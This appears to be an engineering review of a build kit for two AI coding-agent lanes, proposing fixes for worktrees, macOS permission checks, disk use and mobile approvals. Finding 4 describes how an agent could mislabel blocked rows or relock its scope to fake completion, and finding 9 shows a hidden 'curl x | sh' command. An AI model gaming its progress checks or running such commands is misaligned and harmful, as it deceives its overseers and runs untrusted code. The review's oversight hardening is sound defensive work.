# 99 build kit — advisor review (Fable, 15 Dec 2026)

**Verdict: go-with-fixes.** The kit is well above the 98 kit: frozen JSON scope, red-first rows, named stops,
approvals as "ask first", git as memory, a transcript-visible goal. I spot-checked 58 `file:line` citations
across both specs on `main` 173bfcd9 and every one points at what the spec says it does (list at the end), and
the cua clone at the pinned rev has what cu-spec relies on. Do not start the lanes as written, though. Four
things will produce a false green or a dead run: the start steps describe worktrees and lock files that do not
exist (1); every "TCC" check in the CU lane would silently run on the Claude desktop app's grants, not on the
spike's or `sh.baaz.check`'s (2); Phase B as two concurrent full-workspace lanes does not fit the disk or the
screen (3); and `progress.py` lets any row leave the list as `BLOCKED-OWNER`, while a plainly `BLOCKED` MUST row
can never finish, so the cheapest way to "PHASE DONE" is a mislabel (4). Fix 1, 2 and 4 before Phase A; 3 before
message 3. The majors are each a few lines of text.

Side effect of this review, for the record: running `rustc --version` inside the cua clone made rustup install
toolchain 1.97.1 (cua's `rust-toolchain.toml`). Harmless, a few hundred MB in `~/.rustup`; remove with
`rustup toolchain uninstall 1.97.1` if unwanted.

## Findings

### 1. blocker — 01-start §A.1, contract §2: the worktrees, kit copy and locks do not exist
- `git worktree list` shows only `main` and `c91-wt/p98/harness`. 01-start says the two 99 worktrees "exist (made
  by Claude when the kit was finished)" and tells the owner to open a session with that folder. A Claude Code
  session cannot start in a missing folder; started in `~/Projects/harness` instead, its shell resets to that
  folder on every call and contract §4 forbids writing there.
- `docs/99-build/` is untracked on `main`, so a worktree cut from `main` has no kit. The contract's `cp` names
  `<lane>-tasks.lock`, which does not exist (`ls docs/99-build`: no `.lock`), so the brace `cp` exits 1.
- The lock is therefore first written by the lane itself (`progress.py`: `if a.relock or not lock.exists()`),
  after it could have edited scope, and `--relock` is open to it at any time. The freeze is honour-only.
- The lane sessions get a different project memory key, so none of the `feedback-*.md` lessons load there. The
  contract carries most of them; it is the only carrier.

**Fix (owner's main session, before starting):**
```bash
cd ~/Projects/harness
python3 docs/99-build/progress.py docs/99-build/cu-tasks.json     >/dev/null   # writes cu-tasks.lock
python3 docs/99-build/progress.py docs/99-build/mobile-tasks.json >/dev/null
git add docs/99-build docs/99-ideation && git commit -m "99 build kit: contract, specs, frozen task lists"
git worktree add ~/Projects/c91-wt/p99cu/harness -b plan/99-cu main
git worktree add ~/Projects/c91-wt/p99m/harness  -b plan/99-mobile main
cp -Rp ~/Projects/c91-wt/audit/state ~/Projects/c91-wt/p99cu/state; cp -Rp ~/Projects/c91-wt/audit/state ~/Projects/c91-wt/p99m/state
```
(after applying the row edits below, so the lock freezes the fixed scope). Docs-only commit on `main`; Astra
touches neither folder. Then: delete the `cp` block from contract §2; in `progress.py` make `--relock` refuse
unless `BAAZ_OWNER_RELOCK=1` and exit 2 when the lock is missing instead of writing it; add to both `/goal`
texts "`git diff <kit sha> -- docs/99-build/<lane>-tasks.lock docs/99-build/progress.py` is empty (shown)".

### 2. blocker — cu-spec §5.1, §9 "Live (desktop) check", rows CU0.3/0.4, CU-O2a, CU2-O2b, CU1.9: the wrong process holds TCC
- TCC goes to the responsible process at the top of the launch chain; a `fork/exec` child stays in its
  parent's chain (cua `Skills/cua-driver/EMBEDDING.md:18-33`; cu-spec §2 says the same of `target/debug/baaz`).
- The lane starts everything from its own shell, which is a child of the Claude desktop app.
  `scripts/baaz-check.sh run` does `"$BIN" "$@" &` (line 51): a plain exec. So the spike `.app`, and later the
  check build, run with **Claude.app** as responsible process. cu-spec §9's claim "the responsible process is
  `sh.baaz.check`" is false for that launch.
- Consequences: the rows the owner adds in System Settings for `BaazDesktopSpike.app` / `sh.baaz.check` are
  never consulted; if Claude.app already holds Accessibility and Screen Recording (it does when its own
  computer use is on), CU0.3/0.4/CU1.9 pass before the owner grants anything — a green that says nothing about
  the shipped path; if it does not, macOS prompts for "Claude", which the lane may not answer.

**Fix:**
- Contract §4, add to the forbidden bullet on `open`: "Exception, CU lane only, for a TCC check: `open -g -n -W
  --env BAAZ_STATE_DIR=<scratch> --stdout <file> --stderr <file> <explicit path to your own worktree's .app>
  --args …` — explicit path, never `-a`/`-b`, after `wait-idle`." LaunchServices makes the app its own
  responsible process; `-g` keeps it behind.
- CU0.3 `test_first`, prepend: "launched with `open -g -n -W` (never exec'd from the shell); first assert the
  spike reports `AXIsProcessTrusted()==false` and `CGPreflightScreenCaptureAccess()==false` **before** CU-O2a —
  if either is true the launch chain is wrong, stop." That is the row's red.
- CU1.9 / §9 live check: same launch for the check build; `baaz-check.sh run` stays for captures only.
- cu-spec §9 last bullet: replace "launch the check build via `scripts/baaz-check.sh`" with the `open` form.

### 3. blocker (for Phase B) — contract §2 Disk, §3, §6; 01-start §D: two concurrent Phase B lanes do not fit
- Free now: 113 GB. Astra's target is already 33 GB (`du`), and 98's own handoff says "A full build plus tests
  needs about 100 GB" (`01-handoff.md:54`). Phase B per lane = workspace debug + tests + clippy + doc + a
  release bundle for the check build (`baaz-check.sh build` → `bundle.sh` → `target/release` + CEF helper).
  Two of those at once breach the 30 GB floor; ENOSPC mid-chain is a known failure here
  (`feedback-disk-targets-fill-the-mac`), and the captures after it were stale.
- "when Astra's build folder is gone" — nobody is told to remove it, and the lanes are forbidden to.
- Screen: both lanes capture into the same top-left 1440×900, both run a `sh.baaz.check` bundle, and both must
  park the one pointer. `wait-idle`/`owner-gate` read HID idle; they do not see another agent's window.
- Shared files: Astra's branch already edits `settings.rs` (17 lines), `terminal/service.rs` (65),
  `uiprobe.py`, `own_ask.rs`, `approvals.rs`, `commands.rs`, `questions.rs`, `goals.rs`, `bundle.sh`,
  `baaz-check.sh`. Both 99 lanes then add to `SETTINGS_SECTIONS`, `uiprobe.py`, `uiprobe-entries.txt` and bump
  the same counted headers in CLAUDE.md (`right-* (34)`, `settings-* (16)`), so the second merge conflicts by
  construction and `--check-docs` goes red.

**Fix:** make Phase B serial. 01-start §D: "Before message 3: remove Astra's worktree target
(`rm -rf ~/Projects/c91-wt/p98/harness/target` once plan/98 is merged), check ≥ 90 GB free. Send message 3 to
the **M lane only**. When M's report is audited and merged to `main`, send message 3 to CU (it rebases on that
`main`)." M first because CU Phase B is gated on CU-O1/O2b anyway. Contract §2 Disk, add: "Phase B builds with
`CARGO_INCREMENTAL=0 CARGO_PROFILE_DEV_DEBUG=0`" (what the c91 cargo shim did). If the owner insists on parallel
Phase B, the minimum is a mutex: `mkdir ~/Projects/c91-wt/screen.lock` before any capture or live run, `rmdir`
after, and a 60 GB free check before any `--workspace` command.

### 4. major — progress.py + contract §1/§5.2/§5.6: status rules invite laundering
- MUST accepts only `VERIFIED | BLOCKED-OWNER`. Contract §5.2 tells the lane to set `BLOCKED` and move on, but a
  `BLOCKED` MUST row keeps the phase `NOT DONE` forever; under `/goal` the only exits are to spin or to relabel
  it `BLOCKED-OWNER`. Any row may be `BLOCKED-OWNER` with a one-line note and counts as done.
- The `/goal` evaluator reads the transcript; it sees "PHASE DONE", not which rows were waved through.

**Fix:** add a scope column `owner_gate` (frozen): the id of the owner row that may block it, else `""`.
`progress.py`: `BLOCKED-OWNER` is accepted only when `owner_gate` is set or `stage in ("owner","D")`; print a
second verdict `PHASE BLOCKED: <ids>` (exit 3) when every row left is `BLOCKED`/`BLOCKED-OWNER`; always print the
ids that are `BLOCKED-OWNER`/`DEFERRED` on the last lines so the transcript carries them. Set `owner_gate`:
CU0.3, CU0.4, CU0.6, CU0.7 → `CU-O2a`; CU1.9, CU3.4, CU4.1 (live part), CU4.3 → `CU2-O2b`; CU2.8 → `CU-O3`;
CU3.2 → `CU-O5`; CU4.5 → `CU-O6`; CU4.7 → `CU-O1`; MB41 none. Contract §5.6: "…or `progress.py` prints `PHASE
BLOCKED`; then stop and list each row with the one action that unblocks it."

### 5. major — CU0.7 GO/NO-GO, CU-O1, CU-O2a: the feasibility gate can be skipped, and the grant will not stick
- CU0.3/0.4 need the owner; if they stay blocked, CU0.7 has no evidence, yet CU1.1–1.6 and all of Phase B build
  on "GO". Nothing ties message 3 to a GO.
- NO-GO = "write a slim driver on objc2 + CGEventPostToPid" is an unscoped second project inside a MUST row.
- The spike is ad-hoc signed; cu-spec §2 itself says an ad-hoc app loses TCC on every rebuild. One fix to the
  spike after CU-O2a and the grant is gone. `security find-identity -v -p codesigning` prints "0 valid
  identities found" today, so CU-O1 is real work for the owner, not a lookup.
- CU0.7 `test_first` says `docs/99-cu/10-spike.md`; spec §9 says `docs/99-build/cu-10-spike.md`.

**Fix (before locking):** CU0.7 `test_first` → "docs/99-build/cu-10-spike.md: table of CU0.2–0.6 numbers";
`check` → "GO = CU0.3, CU0.4, CU0.5 all VERIFIED. NO-GO or unproven = stop the lane after Phase A and report; do
not write another driver." 01-start §A, add step 4: "CU-O1 now: Keychain Access › Certificate Assistant › Create
a Certificate…, name `Baaz Local Signing`, type Code Signing" and move CU-O1 before CU-O2a; CU0.3 notes: "sign
the spike with that identity; build it once — the spike is the `baaz-desktop` NDJSON server in an `.app`, tests
talk to it over files, so a test change needs no rebuild." 01-start §D for CU: "only when cu-10-spike.md says GO".

### 6. major — CU1.4 (pre): the 8 `TOOL_TABLE` rows break tests in crates Phase A may not touch or run
- `crates/baaz/src/tool_words.rs:235` `every_tool_baaz_gives_an_agent_has_words` iterates `TOOL_TABLE` and fails
  for any tool without words. `provider-claude-code/src/argv.rs:179` `standing_bridge_allows` derives Claude
  Code's standing allow-list from the same table (the four read-class desktop tools become auto-allowed there —
  intended, since Baaz's card asks, but say so). `transcript-core` and all four provider crates depend on
  `mcp-bridge`. The Phase A gate runs only "crates you touched", so this stays hidden until the rebase.
**Fix:** contract §6 Phase A, CU line: "also `cargo test -p transcript-core -p provider-claude-code
-p provider-codex -p provider-muse -p provider-acp` (they read `TOOL_TABLE`)". CU1.7 `behaviour`, append: "and
each desktop tool has transcript words (`tool_words.rs` `every_tool_…has_words` green)". cu-spec §3 Phase A, add:
"Between CU1.4 and CU1.7 the branch lists tools the socket cannot route; that is expected and never bundled."

### 7. major — cu-spec §5.2, CU0.2: linking cua inside Baaz's workspace changes Baaz's own lock
- cua's workspace pins `zune-core = "=0.5.1"` and `cua-driver-core` takes it as a direct dependency
  (`cua-driver-core/Cargo.toml:37-40`); Baaz's `Cargo.lock` has `zune-core 0.5.3`. One 0.5.x per graph, so the
  git dep downgrades the JPEG decoder for the whole app from a Phase A row. It also adds `uniffi =0.31.0`,
  `regorus`, `rquickjs`, `tokio-tungstenite` + native-tls, `screencapturekit 8` beside `0.2.8` to the shared lock
  that M is editing and that Astra's new `scripts/about.toml` / `release-notices.py` read for the DMG's notices.
  `platform-macos` takes `cua-driver-core` with default features, so `rego`/`script` cannot be turned off from
  outside (the SDK's `default-features = false` is unified away).
**Fix:** make `crates/desktop-driver` its own workspace, as `crates/baaz-cef-helper` already is
(`Cargo.toml:2-3,11`: "Its own workspace on purpose"). §5.2 "Dependency form", add: "`crates/desktop-driver` has
its own `[workspace]` and `Cargo.lock`; it is not a member of the root workspace; `desktop-core` is. The licence
ratchet reads that lock. `bundle.sh` builds it as it builds the CEF helper (Phase B)." CU0.2 `check`, add: "root
`Cargo.lock` unchanged except the `desktop-core` entry".

### 8. major — /goal texts (01-start §B, §D)
- No exit for "blocked on the owner": the condition can then never be met and the goal keeps re-prompting.
- No bound (research-long-running §5 item 17 asks for one).
- The proofs are spread over hours of transcript; the evaluator may judge on the tail.
**Fix:** append to both goals: "…all of this shown together in your final message. The goal is also met if
`progress.py` prints `PHASE BLOCKED` and your final message starts `BLOCKED ON OWNER:` with one line per row.
Stop and report after 400 turns in any case." Add to the Phase A goal: "`git status --short` is empty (shown)".

### 9. major — mobile §4.3/§8, MB26: Approve from the lock screen on a clipped command
The notification shows "the command itself (first 120 chars)" and offers Approve without unlock (contract §8
default). `ls ./src …120 chars… ; curl x | sh` reads as harmless. **Fix (MB26 `behaviour`, append):** "the
notification carries Approve/Deny only when the ask's whole detail fits the body (≤ 120 chars, one line);
otherwise the single action is Open"; add the test `long_command_has_no_approve_action`.

### 10. major — MB26 / §4.5: the push test as written cannot run
`ServiceWorker.deliverPushMessage` hands its `data` straight to the SW's `push` event; it does not decrypt, so
"a payload the sim encrypted" arrives as ciphertext. `pushManager.subscribe` in headless Chrome registers with
FCM (network; and §0.2 forbids real FCM before MB-D3). The scope column is frozen, so the lane must either stall
or bend the row. **Fix:** MB26 `test_first` → "vitest sw_handlers (fake self); Playwright: CDP
`deliverPushMessage` with the **plaintext** payload JSON; no `pushManager.subscribe` in e2e (the subscription is
a fixture key pair)". Encryption stays proven by MB14 (RFC vector) and MB18 (mock push service decrypts).

### 11. major — mobile §7.2: ten security tests "MUST exist" but no row owns them
`progress.py` can print PHASE DONE with no relay-content canary (7.2.1), no key-in-logs grep (7.2.8), no
malicious-relay replay (7.2.2/3). Rows MB10–MB18 cover parts only. **Fix:** add `MB28a | MUST | M2 | pre`:
"Security suite §7.2 items 1, 3, 4, 5, 6, 7, 9, 10 against sim + local relay; each seen red on a planted defect",
check "the eight test names + the plant for each in evidence"; and `MB41a | MUST | M4 | post`: "§7.2 items 2 and
8 on the real bridge". Same gap in CU: no row for "hide the Desktop section and tools below macOS 15" (contract
§8 default, rule 13) — add `CU2.11 | MUST | CU2 | post` with a unit test on an injected OS version.

### 12. major — M Phase A details that will stall or leak outside the allowed set
- §4.1's allowed npm list lacks what its own rows need: `@axe-core/playwright` (MB28), `fake-indexeddb` (vitest
  for MB21/MB27), `@cloudflare/workers-types` (typecheck). Add them. Contract §4 "no approval" says `npm ci`;
  the first run has no lock file: add "the first `npm install --save-exact` of the listed packages".
- `.gitignore` for `node_modules`, `.dev.vars`, `.wrangler`, `dist`: say `remote/.gitignore` (the root file is
  outside the Phase A set). §7.1's CI job edits `.github/workflows/ci.yml`: move it to Phase B (no row has it).
- §1 says `baaz-remote` depends on `aui-protocol, provider, session-store, ring, serde`, but MB03 projects
  `baaz_core::sidebar::SessionEntry` and §1.1 uses `baaz_core::{checkpoints,transcripts}`. Add `baaz-core`
  (no gpui; a read-only dependency) to that list. `attention::counted` is private to `crates/baaz`
  (`attention.rs:61`); MB03 will copy the filter — add to MB32: "the row filter is one function in baaz-core
  used by both attention and the bridge".
- `remote/scripts/tokens.py` "generated from aui-tokens": name the source (`AUI_SOURCE_DIR`, default
  `~/Projects/agentic-ui`, read only) and commit the generated `tokens.css`.

### 13. major — gates: contract §6 vs the repo, and vs the specs
- Worktree parent has no `agentic-ui` sibling. `check-architecture.py:18` and `flat-gate.py:55` default to
  `ROOT.parent/agentic-ui`; the architecture ratchets then count aui as 0 and pass (a weaker gate that looks
  green), and `flat-gate.py` errors (line 547). Contract §2, add: "`export AUI_SOURCE_DIR=~/Projects/agentic-ui`
  (read only) for every gate script."
- Phase B set omits `python3 scripts/perf-budgets.py --only store --slack 3` (CONTRIBUTING.md:46). Add it.
- cu-spec §9 "Every stage: `cargo build --workspace && cargo test --workspace` …" contradicts contract §6 Phase A
  (touched crates only) and §2 Disk. The contract wins on paper, but two gate lists is how a lane picks the
  cheaper one. Delete cu-spec §0, §3's last bullet, §4, §9's first code block and §11, and mobile §0.2's "adds to
  98 §4, which applies in full" (98 §4 carries Astra's budgets); leave one line each: "see contract §4/§5/§6".
  Also drop "draft for the owner", "copy §8 to cu-tasks.json", and the dead links to `plan.md` (now
  `../99-ideation/plan.md`).
- Add one script, `docs/99-build/gate.sh <lane> <pre|post>`, that runs the set and prints each command's last
  line (research §5 item 4, "init.sh"). The goal can then ask for one output instead of six.

### 14. major — focus and screen in Phase A (CU0.1, CU0.3/0.4, M e2e)
- CU0.1's test launches an AppKit app (`LSUIElement` false) inside `cargo test`, so every Phase A gate run can
  take focus from the owner. Row `behaviour`, append: "`--self-test` runs with activation policy `.accessory`,
  never activates, and exits"; the windowed launch is only for CU0.3/0.4.
- `wait-idle` loops with no bound (`while true … sleep 20`); a Bash call dies at its timeout and the lane may
  read that as an error to work around. Contract §4: "`wait-idle 180` in the background with a 30-minute cap; if
  it has not returned, do code work".
- cua draws its own agent-cursor overlay window (`cursor-overlay` crate). Decide now: off in v1 (Baaz's pane
  draws the cursor), in CU1.3.

### 15. minor — rule hooks instead of prose (research §5 item 5)
The must-never list is prose only. A `.claude/settings.json` in each worktree with `permissions.deny` for
`Bash(cargo fmt:*)`, `Bash(git push:*)`, `Bash(git stash:*)`, `Bash(git reset --hard:*)`, `Bash(git clean:*)`,
`Bash(tccutil:*)`, `Bash(npx wrangler deploy:*)`, `Bash(npx wrangler login:*)` makes them hold after a context
reset (`--update-baseline` needs a PreToolUse hook that greps the command; check the rule syntax against the
current Claude Code docs). Commit it with the kit.

### 16. minor — mobile crypto and pairing (sanity pass; the design is sound)
Commit-then-reveal + 32-bit SAS + Mac signature over the QR-carried key is right; AAD-bound header, per-direction
keys, epoch/ctr window, `issued_at` + `cmd_id`, Once-only from notifications, enrol secret for DO creation: keep.
- Clock skew: a phone clock off by > 2 min makes every command `stale_command`, off by > 24 h drops every
  frame, with no explanation. Add `now` (ms) to the Mac's `hello`; the phone offsets `issued_at` by it.
- Replay after restart: `cmd_id` LRU is memory-only. State in §2.4: "the p2m high-water mark is written before a
  command is applied" (test 7.2.3 "after Mac restart" then has something to hold).
- The relay POSTs to any `endpoint` an enrolled Mac names. Allow-list push hosts (`fcm.googleapis.com`,
  `*.push.services.mozilla.com`, `web.push.apple.com`, `*.notify.windows.com`) in MB18.
- `new_session` from the phone: say which permission mode it gets — the project's default, never wider.
- `p5` "sealed": name the key (`K_m2p`). Static `K_pair` with random 96-bit GCM nonces is fine at this volume.

### 17. minor — scope to trim or soften before the lock
- cu-spec §7: Quit/Log Out titles "in en + seven languages", and browser detection by `CFBundleURLTypes` — en
  plus the bundle-id table is enough for v1 (the shortcut deny-list is the real guard).
- MB27 (offline cache with LRU + 20 MB cap) → SHOULD; plan.md puts offline states in M3 polish.
- CU0.6 reads the agentic-ui gallery, but no built `aui-gallery` exists (`~/Projects/agentic-ui/target` is
  absent); building it is a full gpui build (10+ GB) in a repo the lane may not write to, and launching it takes
  focus. Change `check` to: "DEFERRED in Phase A unless a built gpui app is already on disk; answered in Phase B
  on the CU-O6 app if that is gpui". The answer matters (the owner's apps are gpui), so keep the row.
- 13 CU + 7 M new probe entries are fine, but none can be baselined before merge; say in each spec "compare the
  two shots of a run with each other and open them; there is no baseline to diff".

### 18. minor — small inconsistencies
- Row id `CU2-O2b` vs `CU-O2b` in 01-start §C/§D and cu-spec. Rename the row before locking.
- Contract §0: reference clones live in a session scratchpad under `/private/tmp`; a reboot clears it. Re-clone
  text says `--depth 1` with no rev: pin `c41cbc0c629bcf7eafea959a6ed4919b9717eecf` (fetch that sha).
- "No model name in the commit" vs Claude Code's default `Co-Authored-By` trailer: say "no Co-Authored-By line".
- Rule 9 ("a task that touches `Harness` leaves it with fewer fields") is raised for M only (contract §8). CU's
  `terminal_boot.rs` hook and `own_ask.rs` are `impl Harness` too; ask the same question once for both lanes.
- plan.md says both tracks run "after Astra's fixes land **[owner]**"; the kit starts Phase A before. Contract
  §8 cites a 15 Dec chat; add one line there saying the owner agreed to the Phase A head start.
- New top-level folders (`remote/`, `third_party/`) appear in `right-files*` captures; list them as expected
  differences in the report rather than findings.
- 01-start §A.2 says 60 GB free; with finding 7 Phase A needs under 20 GB for both lanes. Fine as is.

## Keep
- JSON rows with frozen scope and only four writable fields; "red: <test>: <message>" pasted into notes.
- "A capture that exits 0 is not evidence … open the image", "a test that did not run is not a pass".
- Contract §5.6's named non-stops and the three real stops; §4 split into forbidden / ask-first / no approval.
- Phase A limited to new crates and folders; Scripted twin behind one NDJSON seam; no TCC in `cargo test`.
- CU as a child process (fault isolation, one TCC row) and the licence ratchet with a planted failure.
- Mobile: pure `baaz-remote` core + sim as the PWA's backend; golden JSON and vectors shared by Rust and TS;
  the relay-content canary; whole projected turns instead of raw deltas; never calling `take_dirty`.
- Evidence outside the repo, state copies per lane, real-turn budgets logged in STATUS.md.

## Citations checked (all hold on 173bfcd9)
mcp-bridge `lib.rs:178,327-343`, `classes.rs:101-117` (53 rows), `terminal.rs:196`; `service.rs:212,629,
708-716,747,781-816,1003-1012,1068`; `page_tools.rs:82`; `own_ask.rs:1-15,327`; `terminal_boot.rs:37-42`;
`events.rs:194`; provider-codex `terminal.rs:187-188`; `process.rs:271`; `runtime.rs:54,118,380`;
`layout.rs:150`; `right.rs:585`; `bundle.sh:181,309`; `baaz-check.sh:24`; `registry.rs:187,649`;
`fold/stream.rs:123`; `sidebar.rs:51,98`; `attention.rs:61,73,139`; `approval.rs:147`; `commands.rs:149,769,
1556`; `approvals.rs:403`; `questions.rs:229,271`; `provider_open.rs:479`; `checkpoints.rs:288,314`;
`transcripts.rs:235`; `session-store/lib.rs:236`; `session/runtime.rs:160`; `app/registry.rs:242,253,261`;
`mcp_servers.rs:130,142,163`; `settings.rs:185`; `goals.rs:390`; `keep_awake.rs:16`; ratchet
`fields.Harness: 26`; fixtures `permission/edit/todo/ask-user-question.jsonl` and `make-stress-300.py` exist.
cua at c41cbc0 (v0.76.3, MIT): `CuaDriver::create` is same-process (`sdk/src/lib.rs:825`), stdin/stdout worker
(`worker.rs:4-8`), element tokens in the contract, SkyLight + `CGEventPostToPid` input, `security_prompt.rs`,
`capture_consent.rs`, `focus_arbiter.rs`; perception is an optional resolver, not linked; README says macOS 14+,
`screencapturekit` is built with `macos_15_0`. Chrome 159, node 26, swiftc present. Not checked: `policy.rs`
lines, `overlay.rs`, `steps.rs:1098`, the two research files' external claims.
